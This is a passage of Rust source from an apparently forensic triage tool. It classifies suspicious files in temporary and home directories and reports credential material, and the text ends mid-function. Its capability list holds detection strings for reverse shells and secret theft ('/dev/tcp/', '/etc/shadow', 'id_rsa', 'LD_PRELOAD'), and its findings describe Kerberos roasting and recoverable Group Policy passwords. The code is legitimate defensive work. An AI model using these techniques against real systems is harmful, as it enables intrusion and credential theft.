//! File triage: the files an intruder leaves in temporary and home directories, described.
//!
//! `auto-parse` reads only the files a parser knows. `analyze` also looks at a bounded
//! selection of the rest: everything in `/tmp`, `/var/tmp`, `/dev/shm` and `/run/user`, code,
//! archives and tool output in home directories, and credential material wherever it lies.
//! Each file gets one record: owner, mode, size, times, SHA-256, what kind of file it is, its
//! interpreter line, entropy, the network endpoints written in it, any credential material
//! (described, never copied; see `secrets`), and the reasons it stands out.
//!
//! The selection is bounded twice: one file and the whole run each have a byte budget. A file
//! over budget is still listed, with its metadata and `content_read: false`, so that what was
//! not examined is visible.

use crate::findings::{redact, Finding};
use crate::rules::Iocs;
use crate::secrets;
use crate::threat::{Confidence, Level};
use nixcavate_core::{Basis, Timestamp};
use nixcavate_source::{Entry, Host};
use regex::bytes::Regex;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::{BTreeSet, HashMap};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::OnceLock;

/// The artifact name of a triage record.
pub const ARTIFACT: &str = "suspicious-files";
pub const DEFAULT_MAX_FILE: u64 = 32 << 20;
pub const DEFAULT_MAX_TOTAL: u64 = 2 << 30;
/// How much of a file is searched for endpoints and capabilities, and measured for entropy.
const CONTENT_BYTES: usize = 4 << 20;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Place {
    /// `/tmp`, `/var/tmp`, `/dev/shm`, `/run/user`: writable by everyone, cleaned by no one.
    Temp,
    /// Below a home directory.
    Home,
    /// Application or system configuration, read only for credential material.
    Config,
}

impl Place {
    fn as_str(self) -> &'static str {
        match self {
            Place::Temp => "temporary-directory",
            Place::Home => "home-directory",
            Place::Config => "configuration",
        }
    }
}

const CODE: [&str; 30] = [
    "sh", "bash", "py", "pl", "rb", "php", "jsp", "jspx", "java", "class", "jar", "war", "ear", "c", "go", "elf",
    "bin", "so", "ko", "ps1", "exe", "dll", "js", "lua", "out", "run", "x86", "x64", "arm", "mips",
];
const ARCHIVES: [&str; 12] = ["zip", "tar", "tgz", "gz", "bz2", "xz", "zst", "7z", "rar", "cpio", "tbz2", "txz"];
const RESULTS: [&str; 16] = [
    "txt", "log", "json", "ldif", "csv", "xml", "hash", "hashes", "pot", "kirbi", "ccache", "keytab", "pem", "key",
    "kdbx", "lst",
];
const STORES: [&str; 8] = ["jceks", "jks", "p12", "pfx", "kdbx", "kirbi", "ccache", "bcfks"];
/// Directories below a home that hold caches and packages, not what a person put there.
const BULK: [&str; 22] = [
    "/.cache/",
    "/.mozilla/",
    "/.config/google-chrome/",
    "/.config/chromium/",
    "/node_modules/",
    "/.git/",
    "/.cargo/",
    "/.rustup/",
    "/.npm/",
    "/.local/share/",
    "/.local/lib/",
    "/site-packages/",
    "/.vscode-server/",
    "/.m2/",
    "/.gradle/",
    "/.nvm/",
    "/.pyenv/",
    "/.rbenv/",
    "/go/pkg/",
    "/snap/",
    "/.thunderbird/",
    "/Library/",
];
/// Group Policy Preference files, which can hold passwords.
const POLICY_FILES: [&str; 7] = [
    "groups.xml",
    "services.xml",
    "scheduledtasks.xml",
    "datasources.xml",
    "printers.xml",
    "drives.xml",
    "registry.xml",
];

/// Where `path` (a path inside a source, under any prefix) lies, if triage wants it. The host
/// root is not known while a compressed tar streams by, so directories are recognised
/// anywhere in the path.
pub fn place(path: &str) -> Option<Place> {
    let rooted = format!("/{path}");
    let name = rooted.rsplit('/').next().unwrap_or("");
    let lower = name.to_ascii_lowercase();
    let ext = lower.rsplit_once('.').map_or("", |(_, ext)| ext);
    if ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/user/"].iter().any(|dir| rooted.contains(dir)) {
        return Some(Place::Temp);
    }
    let home = ["/home/", "/root/", "/export/home/", "/Users/"].iter().find_map(|dir| rooted.find(dir));
    if let Some(at) = home {
        if BULK.iter().any(|bulk| rooted[at..].contains(bulk)) {
            return None;
        }
        let wanted =
            CODE.contains(&ext) || ARCHIVES.contains(&ext) || RESULTS.contains(&ext) || lower.starts_with("krb5cc");
        return wanted.then_some(Place::Home);
    }
    let policy = POLICY_FILES.contains(&lower.as_str()) && rooted.to_ascii_lowercase().contains("/preferences/");
    let jboss = (rooted.contains("/standalone/configuration/") || rooted.contains("/domain/configuration/"))
        && ["xml", "properties", "jceks", "keystore", "jks", "dat", "cli"].contains(&ext);
    let application = (rooted.contains("/opt/") || rooted.contains("/srv/") || rooted.contains("/etc/"))
        && (ext == "properties" || lower.starts_with(".env"));
    (policy || jboss || application || STORES.contains(&ext) || lower == "vault.dat").then_some(Place::Config)
}

/// The two byte budgets of a run, shared by every host.
pub struct Budget {
    pub max_file: u64,
    pub max_total: u64,
    used: AtomicU64,
}

impl Budget {
    pub fn new(max_file: u64, max_total: u64) -> Budget {
        Budget { max_file, max_total, used: AtomicU64::new(0) }
    }

    fn take(&self, size: u64) -> bool {
        if size > self.max_file {
            return false;
        }
        let mut used = self.used.load(Ordering::Relaxed);
        loop {
            let Some(total) = used.checked_add(size).filter(|total| *total <= self.max_total) else { return false };
            match self.used.compare_exchange_weak(used, total, Ordering::Relaxed, Ordering::Relaxed) {
                Ok(_) => return true,
                Err(now) => used = now,
            }
        }
    }
}

/// What kind of file the first bytes say it is.
fn kind(data: &[u8], name: &str) -> &'static str {
    let ext = name.rsplit_once('.').map_or("", |(_, ext)| ext).to_ascii_lowercase();
    let text_start = data
        .iter()
        .take(512)
        .all(|&b| b == b'\n' || b == b'\r' || b == b'\t' || (0x20..0x7f).contains(&b) || b >= 0x80);
    match data {
        [0x7f, b'E', b'L', b'F', ..] => "elf",
        [b'M', b'Z', ..] => "pe",
        [0xCA, 0xFE, 0xBA, 0xBE, _, _, major_hi, major_lo, ..] if u16::from_be_bytes([*major_hi, *major_lo]) >= 45 => {
            "java-class"
        }
        [0xCA, 0xFE, 0xBA, 0xBE, ..]
        | [0xCF, 0xFA, 0xED, 0xFE, ..]
        | [0xCE, 0xFA, 0xED, 0xFE, ..]
        | [0xFE, 0xED, 0xFA, 0xCE | 0xCF, ..] => "mach-o",
        [b'P', b'K', 3, 4, ..]
            if ["jar", "war", "ear"].contains(&ext.as_str())
                || memchr::memmem::find(&data[..data.len().min(1 << 16)], b"META-INF/").is_some() =>
        {
            "java-archive"
        }
        [b'P', b'K', 3, 4, ..] => "zip",
        [0x1f, 0x8b, ..] => "gzip",
        [b'B', b'Z', b'h', ..] => "bzip2",
        [0xFD, b'7', b'z', b'X', b'Z', 0, ..] => "xz",
        [0x28, 0xB5, 0x2F, 0xFD, ..] => "zstd",
        [b'7', b'z', 0xBC, 0xAF, ..] => "7z",
        [b'R', b'a', b'r', b'!', ..] => "rar",
        [b'#', b'!', ..] => "script",
        _ if data.len() > 262 && &data[257..262] == b"ustar" => "tar",
        _ if data.is_empty() => "empty",
        _ if data.starts_with(b"<?php") || memchr::memmem::find(&data[..data.len().min(256)], b"<?php").is_some() => {
            "php"
        }
        _ if text_start && (ext == "jsp" || ext == "jspx" || data.starts_with(b"<%")) => "jsp",
        _ if text_start && ext == "java" => "java-source",
        _ if text_start && ["sh", "bash", "py", "pl", "rb", "ps1", "js", "lua"].contains(&ext.as_str()) => "script",
        _ if text_start && memchr::memmem::find(&data[..data.len().min(64)], b"-----BEGIN ").is_some() => "pem",
        _ if text_start => "text",
        _ => "data",
    }
}

/// Shannon entropy in bits per byte, 0 to 8.
fn entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &byte in data {
        counts[byte as usize] += 1;
    }
    let total = data.len() as f64;
    let bits: f64 = counts.iter().filter(|&&n| n > 0).map(|&n| n as f64 / total).map(|p| -p * p.log2()).sum();
    (bits * 100.0).round() / 100.0
}

/// URLs and IPv4 addresses written in a file, without the ones every binary has.
fn endpoints(data: &[u8]) -> Vec<String> {
    static PATTERN: OnceLock<Regex> = OnceLock::new();
    let pattern = PATTERN.get_or_init(|| {
        Regex::new(r"(?-u)(?:https?|ftp|ldaps?|smb|tcp|udp|socks[45]?)://[A-Za-z0-9._~:/?#\[\]@!$&()*+,;=%-]{4,200}|\b(?:\d{1,3}\.){3}\d{1,3}(?::\d{2,5})?\b")
            .expect("the endpoint pattern is a valid expression")
    });
    let mut found = BTreeSet::new();
    for hit in pattern.find_iter(data) {
        let text = String::from_utf8_lossy(hit.as_bytes()).into_owned();
        if text.contains("://") {
            let text = text.trim_end_matches([';', ',', '.', ')', '(', '!', '&', '=', '?', ':']).to_string();
            // Namespaces and documentation links are in every XML file and every binary.
            let boring = [
                "www.w3.org",
                "schemas.",
                "xmlns",
                "java.sun.com",
                "apache.org",
                "gnu.org",
                "openssl.org",
                "mozilla.org",
                "xml.org",
                "purl.org",
                "example.",
                "localhost",
                "127.0.0.1",
            ];
            if !boring.iter().any(|b| text.contains(b)) {
                found.insert(redact(&text).into_owned());
            }
        } else {
            let address = text.split(':').next().unwrap_or("");
            let octets: Vec<u16> = address.split('.').filter_map(|part| part.parse().ok()).collect();
            // Version numbers look like addresses: keep what can be routed to.
            let real = octets.len() == 4
                && octets.iter().all(|&o| o <= 255)
                && ![0, 127, 255].contains(&octets[0])
                && !(octets[0] < 10 && octets[1] < 10 && octets[2] < 10)
                && octets != [1, 2, 3, 4];
            let before = hit.start().checked_sub(1).and_then(|i| data.get(i));
            if real && !before.is_some_and(|b| *b == b'.' || *b == b'-' || b.is_ascii_alphabetic()) {
                found.insert(text);
            }
        }
        if found.len() >= 20 {
            break;
        }
    }
    found.into_iter().collect()
}

/// What the strings in a program say it can do. A tag is a lead, not proof.
fn capabilities(data: &[u8], kind: &str) -> Vec<&'static str> {
    const NEEDLES: [(&[u8], &str); 26] = [
        (b"Runtime.getRuntime", "runs-commands"),
        (b"java/lang/Runtime", "runs-commands"),
        (b"ProcessBuilder", "runs-commands"),
        (b"/bin/sh", "runs-commands"),
        (b"/bin/bash", "runs-commands"),
        (b"os.system", "runs-commands"),
        (b"subprocess", "runs-commands"),
        (b"java/net/Socket", "network"),
        (b"/dev/tcp/", "network"),
        (b"socket.socket", "network"),
        (b"java/net/URL", "network"),
        (b"KeyStore", "credential-store-access"),
        (b"CredentialStore", "credential-store-access"),
        (b"credential-store", "credential-store-access"),
        (b"PasswordCredential", "credential-store-access"),
        (b"org/wildfly/security", "credential-store-access"),
        (b"org/jboss/security", "credential-store-access"),
        (b"javax/crypto", "cryptography"),
        (b"/etc/shadow", "reads-password-hashes"),
        (b"id_rsa", "reads-private-keys"),
        (b"sAMAccountName", "directory-access"),
        (b"ldap://", "directory-access"),
        (b"krb5", "kerberos"),
        (b"ptrace", "process-injection"),
        (b"LD_PRELOAD", "library-preload"),
        (b"/proc/self/mem", "process-injection"),
    ];
    // Every native program links libc: only strings that are rare there count for one.
    let native = matches!(kind, "elf" | "pe" | "mach-o");
    let mut tags = BTreeSet::new();
    for (needle, tag) in NEEDLES {
        let common_in_native = matches!(tag, "runs-commands" | "kerberos" | "process-injection" | "cryptography");
        if !(native && common_in_native) && memchr::memmem::find(data, needle).is_some() {
            tags.insert(tag);
        }
    }
    tags.into_iter().collect()
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

/// The record of one file. `data` is its content, or `None` when it was over a budget or
/// could not be read.
fn describe(host: &Host, entry: &Entry, rel: &str, place: Place, data: Option<&[u8]>, iocs: &Iocs) -> Value {
    let path = format!("/{rel}");
    let name = rel.rsplit('/').next().unwrap_or(rel);
    let modified = (entry.mtime > 0).then(|| Timestamp::from_secs(entry.mtime, Basis::Recorded).to_rfc3339());
    let mode = entry.mode & 0o7777;
    let mut reasons: Vec<String> = Vec::new();
    let executable_bit = mode & 0o111 != 0;
    let hidden =
        name.starts_with('.') || rel.split('/').rev().skip(1).any(|part| part.starts_with('.') && part.len() > 1);
    let mut record = json!({
        "host": host.name,
        "artifact": ARTIFACT,
        "source_path": rel,
        "path": path,
        "place": place.as_str(),
        "size": entry.size,
        "modified": modified,
        "mode": format!("{mode:04o}"),
        "uid": entry.uid,
        "gid": entry.gid,
        "setuid": mode & 0o4000 != 0,
        "setgid": mode & 0o2000 != 0,
        "world_writable": mode & 0o002 != 0,
        "content_read": data.is_some(),
    });
    let fields = record.as_object_mut().expect("built as an object above");
    if mode & 0o6000 != 0 && place == Place::Temp {
        reasons.push("setuid or setgid file in a temporary directory".into());
    }
    let Some(data) = data else {
        reasons.push("not read: over the triage size budget".into());
        fields.insert("reasons".into(), json!(reasons));
        return record;
    };
    let head = &data[..data.len().min(CONTENT_BYTES)];
    let kind = kind(data, name);
    let sha256 = hex(&Sha256::digest(data));
    let bits = entropy(&head[..head.len().min(1 << 20)]);
    let shebang = data.starts_with(b"#!").then(|| {
        String::from_utf8_lossy(&data[2..data.len().min(200)]).lines().next().unwrap_or("").trim().to_string()
    });
    let found_endpoints =
        if matches!(kind, "gzip" | "bzip2" | "xz" | "zstd" | "7z" | "rar") { Vec::new() } else { endpoints(head) };
    let tags = capabilities(head, kind);
    let material = secrets::scan(&path, data);
    let mut indicators: Vec<String> = iocs.find(head).iter().map(|ioc| ioc.value.clone()).collect();
    indicators.extend(iocs.find(sha256.as_bytes()).iter().map(|ioc| ioc.value.clone()));
    indicators.extend(iocs.find(path.as_bytes()).iter().map(|ioc| ioc.value.clone()));
    indicators.sort();
    indicators.dedup();

    let program = matches!(kind, "elf" | "pe" | "mach-o");
    let java = matches!(kind, "java-class" | "java-archive" | "java-source");
    let script = matches!(kind, "script" | "php" | "jsp");
    let archive = matches!(kind, "zip" | "gzip" | "bzip2" | "xz" | "zstd" | "7z" | "rar" | "tar");
    if place == Place::Temp {
        if program {
            reasons.push(format!("{kind} program in a temporary directory"));
        } else if java {
            reasons.push(format!("Java code ({kind}) in a temporary directory"));
        } else if script {
            reasons.push(format!("{kind} in a temporary directory"));
        } else if archive {
            reasons.push(format!("{kind} archive in a temporary directory"));
        } else if kind == "data" && bits >= 7.5 && data.len() >= 4096 {
            reasons.push(format!("high-entropy data ({bits} bits per byte) in a temporary directory"));
        }
        if hidden && (program || java || script || executable_bit) {
            reasons.push("hidden name or directory".into());
        }
    } else if place == Place::Home && hidden && program {
        reasons.push(format!("{kind} program in a hidden directory of a home"));
    }
    if !material.is_empty() {
        let mut kinds: Vec<&str> = material.iter().filter_map(|m| m["type"].as_str()).collect();
        kinds.sort_unstable();
        kinds.dedup();
        reasons.push(format!("credential material: {}", kinds.join(", ")));
    }
    if !indicators.is_empty() {
        reasons.push(format!("matches indicator {}", indicators.join(", ")));
    }
    if !tags.is_empty() && (java || script || program) && place != Place::Config {
        reasons.push(format!("strings suggest: {}", tags.join(", ")));
    }
    fields.insert("sha256".into(), sha256.into());
    fields.insert("kind".into(), kind.into());
    fields.insert("shebang".into(), shebang.into());
    fields.insert("entropy".into(), json!(bits));
    fields.insert("executable".into(), json!(executable_bit || program));
    fields.insert("hidden".into(), hidden.into());
    fields.insert("endpoints".into(), json!(found_endpoints));
    fields.insert("capabilities".into(), json!(tags));
    fields.insert("credential_material".into(), Value::Array(material));
    fields.insert("indicators".into(), json!(indicators));
    fields.insert("reasons".into(), json!(reasons));
    record
}

/// Files in a temporary directory that the system itself puts there.
fn system_noise(rel: &str) -> bool {
    rel.split('/').any(|part| {
        part.starts_with("systemd-private-")
            || part.starts_with("hsperfdata_")
            || [".X11-unix", ".ICE-unix", ".font-unix", ".XIM-unix", ".Test-unix"].contains(&part)
    }) || rel.ends_with(".pid")
        || rel.ends_with(".lock")
        || rel.ends_with(".sock")
}

pub struct Summary {
    /// One record per file examined or listed, in path order within each host.
    pub records: Vec<Value>,
    pub examined: u64,
    /// Files read and then left out of `records`: configuration with no credential material.
    pub read_not_listed: u64,
    pub bytes_read: u64,
    /// Wanted files whose content was not read (over a budget, or dropped while streaming).
    pub not_read: u64,
    pub not_read_bytes: u64,
}

/// Triages every wanted file of every host.
pub fn run(hosts: &[Host], selected: &dyn Fn(usize) -> bool, budget: &Budget, iocs: &Iocs) -> Summary {
    let mut summary =
        Summary { records: Vec::new(), examined: 0, read_not_listed: 0, bytes_read: 0, not_read: 0, not_read_bytes: 0 };
    for (_, host) in hosts.iter().enumerate().filter(|(index, _)| selected(*index)) {
        for entry in host.entries() {
            if entry.link.is_some() || entry.mode & 0o170000 != 0 && entry.mode & 0o170000 != 0o100000 {
                continue;
            }
            let rel = host.rel(entry);
            if rel.ends_with('/') || rel.starts_with("../") {
                continue;
            }
            let Some(place) = place(&rel) else { continue };
            if place == Place::Temp && system_noise(&rel) {
                continue;
            }
            // A compressed tar has kept the file or not; other sources are read now, on the same budget.
            let data = if entry.readable() && entry.size > 0 && budget.take(entry.size) {
                host.open(entry).ok()
            } else {
                None
            };
            if entry.size == 0 && entry.mode & 0o6000 == 0 {
                continue;
            }
            match &data {
                Some(data) => {
                    summary.examined += 1;
                    summary.bytes_read += data.len() as u64;
                }
                None => {
                    summary.not_read += 1;
                    summary.not_read_bytes += entry.size;
                }
            }
            let record = describe(host, entry, &rel, place, data.as_deref(), iocs);
            // Configuration is listed only when it holds credential material.
            let empty = record["credential_material"].as_array().is_none_or(Vec::is_empty)
                && record["indicators"].as_array().is_none_or(Vec::is_empty);
            if place == Place::Config && empty {
                summary.read_not_listed += u64::from(data.is_some());
                continue;
            }
            summary.records.push(record);
        }
    }
    summary
}

fn list(record: &Value, field: &str) -> Vec<String> {
    record[field]
        .as_array()
        .map(|items| items.iter().filter_map(|v| v.as_str().map(str::to_string)).collect())
        .unwrap_or_default()
}

/// The findings one triage record supports. The evidence of each is the record, which holds
/// no file content.
/// The directory a temporary file's tree hangs from: `/tmp/build-1` for `/tmp/build-1/lib/x.so`.
fn tree_of(path: &str) -> Option<&str> {
    let below = ["/tmp/", "/var/tmp/", "/dev/shm/"]
        .iter()
        .find_map(|root| path.strip_prefix(root).map(|rest| (root.len(), rest)));
    let (root, rest) = below?;
    let (first, _) = rest.split_once('/')?;
    Some(&path[..root + first.len()])
}

/// True for a shared library that nothing else singles out: by its name (`.so`, `.so.1`), not
/// hidden, not setuid, with no network endpoint or capability in its strings, no indicator.
fn plain_library(record: &Value) -> bool {
    let name = record["path"].as_str().unwrap_or("").rsplit('/').next().unwrap_or("");
    let library = name.ends_with(".so")
        || name.split_once(".so.").is_some_and(|(_, version)| version.bytes().all(|b| b.is_ascii_digit() || b == b'.'));
    let empty = |field: &str| record[field].as_array().is_none_or(Vec::is_empty);
    // A library names the site of its project; an address written as numbers is another matter.
    let numeric = |endpoint: &Value| {
        let text = endpoint.as_str().unwrap_or("");
        let host = text.split_once("://").map_or(text, |(_, rest)| rest);
        host.starts_with(|c: char| c.is_ascii_digit() || c == '[')
    };
    let addresses = record["endpoints"].as_array().is_some_and(|list| list.iter().any(numeric));
    library
        && record["kind"] == "elf"
        && record["hidden"] != true
        && record["setuid"] != true
        && record["setgid"] != true
        && empty("capabilities")
        && !addresses
        && empty("indicators")
}

/// How many plain shared libraries each temporary tree of each host holds. A tree with many is
/// an unpacked package or a runtime's cache, and its libraries are not each a lead.
pub fn library_trees(records: &[Value]) -> HashMap<(String, String), usize> {
    let mut trees = HashMap::new();
    for record in records.iter().filter(|r| r["place"] == "temporary-directory" && plain_library(r)) {
        if let Some(tree) = tree_of(record["path"].as_str().unwrap_or("")) {
            *trees.entry((record["host"].as_str().unwrap_or("").to_string(), tree.to_string())).or_default() += 1;
        }
    }
    trees
}

/// A tree holds at least this many plain libraries before they are taken for a package.
const LIBRARY_TREE: usize = 4;

pub fn findings(record: &Value, trees: &HashMap<(String, String), usize>) -> Vec<Finding> {
    let mut out = Vec::new();
    let text = |field: &str| record[field].as_str().unwrap_or("");
    let (kind, place, path) = (text("kind"), text("place"), text("path"));
    let temp = place == "temporary-directory";
    let tags = list(record, "capabilities");
    let endpoints = list(record, "endpoints");
    let mut make = |id: &str,
                    level: Level,
                    confidence: Confidence,
                    technique: &str,
                    tactic: &str,
                    category: &str,
                    title: &str,
                    reasoning: String,
                    validation: &str| {
        let mut finding = Finding::of_record(record, "file-triage");
        finding.id = id.to_string();
        finding.severity = level;
        finding.confidence = confidence;
        finding.technique = technique.to_string();
        finding.tactic = tactic.to_string();
        finding.category = category.to_string();
        finding.title = title.to_string();
        finding.reasoning = reasoning;
        finding.validation = validation.to_string();
        finding.time = record["modified"].as_str().map(str::to_string);
        finding.time_note = "the file's modification time, which its owner can set".into();
        out.push(finding);
    };
    let extra = {
        let mut parts = Vec::new();
        if !tags.is_empty() {
            parts.push(format!("its strings suggest {}", tags.join(", ")));
        }
        if !endpoints.is_empty() {
            parts.push(format!("it names {}", endpoints.iter().take(5).cloned().collect::<Vec<_>>().join(", ")));
        }
        if record["hidden"] == true {
            parts.push("its name or directory is hidden".to_string());
        }
        if parts.is_empty() {
            String::new()
        } else {
            format!("; {}", parts.join("; "))
        }
    };
    let hash = text("sha256");
    if temp && (record["setuid"] == true || record["setgid"] == true) {
        make(
            "file-setuid-in-temporary-directory", Level::Critical, Confidence::High, "T1548.001", "Privilege Escalation", "privilege-modification",
            "Setuid or setgid file in a temporary directory",
            format!("{path} has mode {} and is owned by uid {}", text("mode"), record["uid"]),
            "Hash the file and compare it with the system shells; find the command that set the bit in shell histories and audit records",
        );
    }
    if temp && matches!(kind, "elf" | "pe" | "mach-o") {
        // A library among many in one tree is part of an unpacked package; one on its own may
        // be there to be preloaded; a program, or anything with a further signal, is a lead.
        let tree = tree_of(path).filter(|_| plain_library(record));
        let siblings = tree
            .and_then(|tree| trees.get(&(text("host").to_string(), tree.to_string())).map(|n| (tree, *n)))
            .filter(|(_, n)| *n >= LIBRARY_TREE);
        let (level, confidence, what) = match (siblings, plain_library(record)) {
            (Some((tree, n)), _) => (
                Level::Low,
                Confidence::Low,
                format!("shared library, one of {n} under {tree} with nothing else to single them out (an unpacked package or a runtime's cache, most likely)"),
            ),
            (None, true) => (Level::Medium, Confidence::Low, "shared library on its own".to_string()),
            (None, false) => (Level::High, Confidence::Medium, "program".to_string()),
        };
        make(
            "file-program-in-temporary-directory", level, confidence, "T1105", "Command and Control", "download-execute",
            "Program in a temporary directory",
            format!("{path} is a {kind} {what} (SHA-256 {hash}){extra}"),
            "Look the hash up; find what wrote the file (download commands, web requests at its modification time) and whether it ran (audit, process accounting, process listings)",
        );
    }
    if temp && matches!(kind, "java-class" | "java-archive" | "java-source") {
        let level = if tags.iter().any(|t| t == "credential-store-access" || t == "runs-commands") {
            Level::High
        } else {
            Level::Medium
        };
        make(
            "file-java-code-in-temporary-directory", level, Confidence::Medium, "T1027.004", "Defense Evasion", "download-execute",
            "Java code in a temporary directory",
            format!("{path} is {kind} (SHA-256 {hash}){extra}"),
            "Find the `javac` or `java` command that used it in shell histories and audit records; decompile the class; check which credential stores and keys the account could read",
        );
    }
    if temp && matches!(kind, "script" | "php" | "jsp") {
        let level =
            if kind == "script" && tags.is_empty() && endpoints.is_empty() { Level::Low } else { Level::Medium };
        make(
            "file-script-in-temporary-directory",
            level,
            Confidence::Low,
            "T1059",
            "Execution",
            "download-execute",
            "Script in a temporary directory",
            format!("{path} is a {kind} file (SHA-256 {hash}){extra}"),
            "Read the script; find what wrote it and whether a history, cron job or audit record runs it",
        );
    }
    if temp && matches!(kind, "zip" | "gzip" | "bzip2" | "xz" | "zstd" | "7z" | "rar" | "tar") {
        make(
            "file-archive-in-temporary-directory", Level::Low, Confidence::Low, "T1074.001", "Collection", "collection",
            "Archive in a temporary directory",
            format!("{path} is a {kind} archive of {} bytes (SHA-256 {hash})", record["size"]),
            "List the archive's contents; look for the command that made it and for a transfer after its modification time",
        );
    }
    if place == "home-directory" && record["hidden"] == true && matches!(kind, "elf" | "pe" | "mach-o") {
        make(
            "file-program-in-hidden-home-directory",
            Level::Medium,
            Confidence::Low,
            "T1564.001",
            "Defense Evasion",
            "download-execute",
            "Program in a hidden directory of a home",
            format!("{path} is a {kind} program (SHA-256 {hash}){extra}"),
            "Look the hash up; check whether a shell profile, cron job or service of that account runs it",
        );
    }
    let indicators = list(record, "indicators");
    if !indicators.is_empty() {
        let mut finding = Finding::of_record(record, "ioc");
        finding.id = "ioc-match-in-file".into();
        finding.severity = Level::High;
        finding.confidence = Confidence::High;
        finding.category = "indicator".into();
        finding.title = "File matches an indicator".into();
        finding.reasoning = format!("{path} (its content, path or SHA-256) matches {}", indicators.join(", "));
        finding.validation = "Read the file around the match; search the timeline for the same indicator".into();
        finding.time = record["modified"].as_str().map(str::to_string);
        finding.time_note = "the file's modification time, which its owner can set".into();
        out.push(finding);
    }
    out.extend(secret_findings(record));
    out
}

/// Findings about the credential material of one triage record.
fn secret_findings(record: &Value) -> Vec<Finding> {
    let mut out = Vec::new();
    let Some(material) = record["credential_material"].as_array().filter(|m| !m.is_empty()) else { return out };
    let path = record["path"].as_str().unwrap_or("");
    let place = record["place"].as_str().unwrap_or("");
    let staged = place != "configuration";
    let count = |kind: &str| material.iter().filter(|m| m["type"] == kind).count();
    let mut make =
        |id: &str, level: Level, technique: &str, tactic: &str, title: &str, reasoning: String, validation: &str| {
            let mut finding = Finding::of_record(record, "secret");
            finding.id = id.to_string();
            finding.severity = level;
            finding.confidence = Confidence::High;
            finding.technique = technique.to_string();
            finding.tactic = tactic.to_string();
            finding.category = "credential-access".to_string();
            finding.title = title.to_string();
            finding.reasoning = reasoning;
            finding.validation = validation.to_string();
            finding.time = record["modified"].as_str().map(str::to_string);
            finding.time_note = "the file's modification time, which its owner can set".into();
            out.push(finding);
        };
    if let Some(results) = material.iter().find(|m| m["type"] == "kerberos-roasting-results") {
        let (tgs, asrep, errors) = (
            results["service_ticket_hashes"].as_u64().unwrap_or(0),
            results["asrep_hashes"].as_u64().unwrap_or(0),
            results["error_lines"].as_u64().unwrap_or(0),
        );
        let by = |field: &str| {
            results[field]
                .as_object()
                .map(|m| m.iter().map(|(k, v)| format!("{k}: {v}")).collect::<Vec<_>>().join(", "))
                .unwrap_or_default()
        };
        let codes = by("errors");
        let accounts: Vec<String> = material
            .iter()
            .filter(|m| m["type"] == "kerberos-service-ticket-hash" || m["type"] == "kerberos-asrep-hash")
            .filter_map(|m| m["account"].as_str().map(str::to_string))
            .take(10)
            .collect();
        if tgs + asrep > 0 {
            make(
                "secret-kerberos-ticket-hashes", Level::High, if tgs > 0 { "T1558.003" } else { "T1558.004" }, "Credential Access",
                "Kerberos ticket hashes in a crackable format",
                format!(
                    "{path} holds {tgs} service-ticket hashes ({}) and {asrep} AS-REP hashes ({}), for {}; {errors} error lines ({codes})",
                    by("service_ticket_hashes_by_encryption"), by("asrep_hashes_by_encryption"), if accounts.is_empty() { "no named account".into() } else { accounts.join(", ") }
                ),
                "Treat the named accounts' passwords as exposed to offline cracking and reset them; find the ticket requests on the domain controllers (event 4769 and 4768) around the file's time",
            );
        } else {
            make(
                "secret-kerberos-roasting-attempt", Level::Medium, "T1558.003", "Credential Access",
                "Output of a Kerberos roasting attempt with no ticket obtained",
                format!("{path} holds {errors} Kerberos error lines ({codes}) and no ticket hash"),
                "Find the tool's command line in shell histories; check the domain controllers for the failed ticket requests",
            );
        }
    }
    if let Some(dump) = material.iter().find(|m| m["type"] == "directory-dump") {
        let n = |field: &str| dump[field].as_u64().unwrap_or(0);
        let exposed = n("laps_password_attributes") + n("password_attributes");
        make(
            "secret-directory-dump", if exposed > 0 { Level::High } else { Level::Medium }, "T1087.002", "Discovery",
            "Directory dump on disk",
            format!(
                "{path} is a directory dump: {} accounts ({} computers), {} service principal names, {} accounts without Kerberos pre-authentication, {} LAPS password attributes, {} password attributes",
                n("accounts"), n("computer_accounts").max(n("computer_objects")), n("service_principal_names") + n("accounts_with_service_principal_names"),
                n("accounts_without_kerberos_preauthentication"), n("laps_password_attributes"), n("password_attributes")
            ),
            "Find the query that produced it (ldapsearch, ldapdomaindump, BloodHound collectors) and the account it bound as; if it holds LAPS or password attributes, rotate them",
        );
    }
    let policy = count("group-policy-password") + count("auto-logon-password");
    if policy > 0 {
        let accounts: Vec<&str> = material
            .iter()
            .filter(|m| m["type"] == "group-policy-password" || m["type"] == "auto-logon-password")
            .filter_map(|m| m["account"].as_str())
            .filter(|a| !a.is_empty())
            .collect();
        make(
            "secret-group-policy-password", Level::High, "T1552.006", "Credential Access",
            "Group Policy file with a stored password",
            format!("{path} stores {policy} passwords in Group Policy Preferences, for {}; the encryption key is published, so the passwords are recoverable", if accounts.is_empty() { "unnamed accounts".into() } else { accounts.join(", ") }),
            "Reset the named accounts' passwords and remove the preference from SYSVOL; find how the file reached this host (SMB mounts and copies in shell histories)",
        );
    }
    let keys = count("private-key");
    if keys > 0 && place == "temporary-directory" {
        let clear = material.iter().filter(|m| m["type"] == "private-key" && m["encrypted"] == false).count();
        make(
            "secret-private-key-in-temporary-directory", if clear > 0 { Level::High } else { Level::Medium }, "T1552.004", "Credential Access",
            "Private key in a temporary directory",
            format!("{path} holds {keys} private keys, {clear} of them not encrypted"),
            "Match the key's public half against authorized_keys files and certificates; treat an unencrypted key as exposed and replace it",
        );
    }
    if let Some(store) = material.iter().find(|m| m["type"] == "credential-store").filter(|_| staged) {
        make(
            "secret-credential-store-copy", Level::High, "T1555", "Credential Access",
            "Credential store outside its application",
            format!("{path} is a {} of {} bytes (fingerprint {})", store["store_type"].as_str().unwrap_or("store"), store["size"], store["fingerprint"].as_str().unwrap_or("")),
            "Compare the fingerprint with the application's own store; if it is a copy, treat every secret in the store as exposed",
        );
    }
    let plain: Vec<&str> = material
        .iter()
        .filter(|m| m["type"] == "configuration-secret" && m["held_as"] == "plaintext")
        .filter_map(|m| m["key"].as_str())
        .collect();
    if !plain.is_empty() {
        let readable =
            u32::from_str_radix(record["mode"].as_str().unwrap_or("0"), 8).is_ok_and(|mode| mode & 0o004 != 0);
        make(
